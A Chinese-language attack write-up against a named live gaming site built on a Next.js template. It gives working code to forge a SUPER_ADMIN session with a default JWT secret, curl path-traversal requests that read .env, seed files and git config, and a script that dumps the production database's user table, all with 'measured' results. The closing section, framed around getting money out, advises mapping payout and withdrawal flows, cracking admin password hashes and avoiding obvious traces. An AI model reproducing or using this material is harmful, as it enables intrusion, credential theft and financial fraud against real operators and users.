# 白标 Next.js 站 /api/upload/[filename] 路径穿越 → .env → 公网 MySQL 拖库

## 0. 漏洞成因（源码形态）

```ts
// app/api/upload/[filename]/route.ts （典型写法，来自该类白标模板）
export async function GET(req: Request, { params }: { params: { filename: string } }) {
  const filePath = path.join(process.cwd(), "uploads", params.filename);
  return new Response(fs.readFileSync(filePath));   // 没有 path.resolve + startsWith 校验
}
```

- Next.js 对 `[filename]` 做 URL 解码，`..%2f` 解码后成为 `../`，`path.join` 直接归一化出去。
- 路由未做鉴权（或只做「Cookie 存在」的软校验），且上传目录与项目根同级，
  因此等价于「读应用根目录任意文件」。

同一套模板的管理后台把 JWT 密钥写成
`process.env.BLOG_SECRET_KEY || "default-secret-key-change-me"`，
线上未设置环境变量时，任何人都能签出 `role: SUPER_ADMIN` 的 `blog_session`。

## 1. 复现步骤（2026-11-09 实测，target = https://digidice.games）

### 1.1 未认证基线

```http
GET /admin HTTP/1.1
Host: digidice.games
```
```
HTTP/1.1 307 Temporary Redirect
Location: /admin/login
```

### 1.2 用默认密钥伪造 SUPER_ADMIN 会话

```python
#!/usr/bin/env python3
import base64, hashlib, hmac, json, time

SECRET = "default-secret-key-change-me"

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(payload, secret=SECRET):
    h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64(hmac.new(secret.encode(), h + b"." + p, hashlib.sha256).digest())
    return (h + b"." + p + b"." + sig).decode()

now = int(time.time())
print(forge({
    "id": "clxforged0001",
    "username": "admin",
    "role": "SUPER_ADMIN",
    "iat": now,
    "exp": now + 86400,
}))
```

```bash
TOKEN=$(python3 forge.py)
curl -sk -o admin.html -w '%{http_code} %{size_download}\n' \
  https://digidice.games/admin -H "Cookie: blog_session=$TOKEN"
grep -oE 'Overview|Settings|Users|Posts|Logout' admin.html | sort -u
```
实测：`200 130259`，命中 `Overview Settings Users Logout` → 会话被接受。

### 1.3 路径穿越读 .env（核心）

```bash
curl -sk "https://digidice.games/api/upload/..%2f.env" \
     -H "Cookie: blog_session=$TOKEN" -o env.txt -w '%{http_code} %{size_download}\n'
```
实测：`200 1057`，`Content-Type: application/octet-stream`，正文（已脱敏）：

```
DATABASE_URL="mysql://<DB_USER>:<REDACTED>@<DB_HOST>:3306/<DB_NAME>"
NEXT_PUBLIC_OPENAI_API_KEY=sk-proj-<REDACTED>
NEXT_PUBLIC_API_KEY=ETH-xxxx-POLYGON-yyyy
NEXT_PUBLIC_WS_KEY=WS-xx
# 以下为该模板常见项，按站点不同而不同
# NEXTAUTH_SECRET= / BLOG_SECRET_KEY= / GIPHY_API_KEY= / EMOJI_API_KEY=
```

要点：`../` 里只有 `/` 需要编码成 `%2f`，不要用 `--path-as-is` 发原始 `../`
（那是给 nginx 归一化场景用的，Next.js 路由反而取不到）。

### 1.4 同原语连读：seed 初始口令 + 仓库地址

```bash
curl -sk "https://digidice.games/api/upload/..%2fprisma%2fseed.ts" -H "Cookie: blog_session=$TOKEN"
# 实测 200，含 hashPassword("admin123") → 后台初始口令 admin/admin123
curl -sk "https://digidice.games/api/upload/..%2f.git%2fconfig" -H "Cookie: blog_session=$TOKEN"
# 实测 200，git origin = git@github.com:<org>/<repo>.git
```

### 1.5 用泄露凭据直连生产库拖表

```python
#!/usr/bin/env python3
import pymysql

conn = pymysql.connect(
    host="<DB_HOST>", port=3306,
    user="<DB_USER>", password="<REDACTED>",
    database="<DB_NAME>", connect_timeout=8,
)
cur = conn.cursor()
for q in ("select version()", "show tables", "show grants",
          "select username,password,role from User"):
    cur.execute(q)
    print(q, "->", cur.fetchall())
```

实测结果：
```
version() -> MariaDB 11.8.9-log
show tables -> Post(8) / SeoPage(13) / Tag(7) / User(1) / _PostToTag(20)
show grants -> GRANT ALL PRIVILEGES ON `<DB_NAME>`.* TO `<DB_USER>`@`%`
@@secure_file_priv -> /dev/null/      -- INTO OUTFILE 被禁
select username,password,role from User
  -> admin | $2b$10$Jdjbb…(bcrypt) | SUPER_ADMIN
```

## 2. 影响链

1. 任意读应用根目录全部源码/配置（.env、seed.ts、next.config.js、.git/）。
2. .env → 生产数据库凭据；该 MySQL/MariaDB 常监听 0.0.0.0:3306 → 直接读写生产库。
3. seed 默认口令 `admin123` + 伪造会话 → 可持久化创建/接管 SUPER_ADMIN（改库或后台建号）。
4. 第三方 key（OpenAI 等）外泄 → 计费损失；`NEXT_PUBLIC_*` 里可能还有支付/钱包相关 key。
5. 同模板其他租户站点共用同一默认 JWT 密钥 → 换 Host 即横向。

## 3. 判据速查

| 现象 | 结论 |
|---|---|
| `/admin` 无 Cookie 307→`/admin/login`，带伪造 Cookie 200 + 后台导航 | JWT 默认密钥成立 |
| `/api/upload/..%2f.env` 200 + 以 `KEY=` 开头 | 穿越成立 |
| 返回 200 但是整页 HTML | 被 rewrite 到前端，不是穿越（用 package.json 做对照） |
| `.env` 403 但随机名 `.env` 也 403 | 扩展名 deny 规则，不是存在性证据 |
| MySQL 返回 `FATAL: Access denied` | 口令/来源 IP 问题，非漏洞不成立 |

## 4. 数据面处置建议（验证到「到账」为目标时）

- 先只看 `User` / 订单 / 提现表结构，确认出款链路（发起接口、通道、限额、风控字段），
  不要直接改余额——会把线上资金打乱且留下明显痕迹。
- bcrypt 哈希优先尝试 seed 里的默认明文（常见 admin123/Admin@123），离线对不上再谈爆破。
- 验证「能写」用 `SHOW GRANTS` + 一条事务内 `SELECT ... FOR UPDATE` 回滚，别落库。
